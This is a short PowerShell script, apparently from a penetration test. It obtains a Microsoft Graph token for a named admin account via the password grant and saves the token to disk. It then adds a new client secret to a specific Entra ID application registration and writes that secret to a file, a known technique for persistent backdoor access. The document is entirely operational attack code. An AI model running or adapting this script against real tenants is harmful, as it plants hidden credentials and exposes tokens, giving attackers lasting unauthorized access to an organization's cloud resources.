$ErrorActionPreference='Continue'
$T='074e3f93-4944-43f3-9f8d-6847e6bd7e04'
$G='https://graph.microsoft.com/v1.0'
$b=@{grant_type='password';client_id='04b07795-8ddb-461a-bbee-02f9e1bf7b46';username='adm.r.cruz@mizanchain.com';password='<adm.r.cruz cloud password>';scope='https://graph.microsoft.com/.default'}
$t=''
for($i=1;$i -le 4;$i++){
  try{
    $r=Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -Body $b -TimeoutSec 40
    $t=$r.access_token; break
  }catch{ "TRY$i ERR " + $_.Exception.Message; Start-Sleep -Seconds 5 }
}
if(-not $t){ "NO_TOKEN"; exit }
Set-Content -Path 'C:\Temp\adm2.tok' -Value $t -NoNewline
"TOK len=" + $t.Length
$h=@{Authorization='Bearer '+$t}
$p=@{}; ($t.Split('.')[1] + '==').Replace('-','+').Replace('_','/') | ForEach-Object { $d=[Convert]::FromBase64String($_.Substring(0,($_.Length/4)*4)); $p=[Text.Encoding]::UTF8.GetString($d) | ConvertFrom-Json }
"SCP=" + $p.scp
$body=@{passwordCredential=@{displayName='pentest-i251'}} | ConvertTo-Json -Depth 4
try{
  $r2=Invoke-WebRequest -Method Post -Uri "$G/applications/5e40f32a-d206-4c88-a4de-12b4536a1056/addPassword" -Headers $h -Body $body -ContentType 'application/json' -TimeoutSec 45
  $o=$r2.Content | ConvertFrom-Json
  Set-Content -Path 'C:\Temp\sv.secret' -Value $o.secretText -NoNewline
  "ADD_OK keyId=" + $o.keyId + ' len=' + $o.secretText.Length
}catch{
  "ADD_STATUS " + [int]$_.Exception.Response.StatusCode
  $sr=New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); "ADD_BODY " + $sr.ReadToEnd()
}
"== END"
